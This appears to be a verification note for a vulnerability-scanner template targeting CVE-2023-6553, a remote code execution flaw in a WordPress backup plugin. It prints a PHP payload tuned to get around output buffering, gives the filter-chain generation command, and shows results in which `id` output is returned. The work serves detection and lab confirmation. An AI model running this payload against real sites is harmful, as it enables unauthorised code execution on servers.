# 6553 buffering verification — 2026-11-20 (D-103 follow-up)

Local reproduction of the endpoint's output buffering for the derived
`CVE-2023-6553-impact` template. **Not a lab measurement.**

## Why

The lab measured the first revision (`<?php system("id");?>`) with a **0-byte
body** on the affected deployment: `backup-heart.php` runs

```php
ob_start();
require_once $content_dir . '/backup-heart.php';   // the php://filter chain
ob_end_clean();
exit;
```

so a print-only payload's output is discarded by `ob_end_clean()`.

## Fix and evidence

Shipped payload (39 bytes, hard-coded):

```php
<?php ob_end_flush();system("id");die?>
```

- `ob_end_flush()` ends the endpoint's buffer so the output is not trapped in it;
- `system("id")` is the same single read-only `id`;
- `die` (= `exit`) terminates the script before the endpoint's `ob_end_clean()`.

The full `while(ob_get_level()){ob_end_flush();}` loop was measured at
**13 757 header bytes** — above Apache's 8 190-byte `LimitRequestFieldSize`
default — so it cannot be shipped in a header. The single flush + `die` covers
the measured endpoint; any remaining nested buffer is flushed by PHP at request
shutdown.

## Run

```bash
python3 verify_6553_buffering.py --generator /path/to/php_filter_chain_generator.py
```

The generator is the synacktiv tool
(<https://github.com/synacktiv/php_filter_chain_generator>, `main`) and is **not**
vendored here. With `--generator` the script also regenerates the chain from the
documented payload and asserts it equals the shipped header.

## Result (`output-2026-11-20.txt`)

| harness (`ob_start(); … ; ob_end_clean(); exit;`) | stdout | `uid=…gid=…` |
|---|---|---|
| control: `system('id');` (print-only) | 0 bytes | no |
| rev. 1 chain (print-only payload, 4 114 B) | 0 bytes | no |
| shipped chain (flush+die payload, 7 725 B) | 124 bytes | **yes** |

`first bytes: b'uid=1000(walkzz) gid=1000(walkzz) groups=…'`

Chain regeneration: `regenerated == shipped : True` (7 725-byte header value).

## Limits

- PHP 8.4 **CLI** SAPI. The CLI flushes output buffers at shutdown; Apache/mod_php
  is expected to behave the same way, but the deployment itself is not measured
  here. The lab must confirm the `uid=` body.
- The chain depends on the target PHP's `iconv` charset support; the harness runs
  on the host PHP, not the container's.
- `tests/test_phase46_6553_impact.py::test_g_…` embeds the same control/shipped
  comparison and skips when `php` is absent.
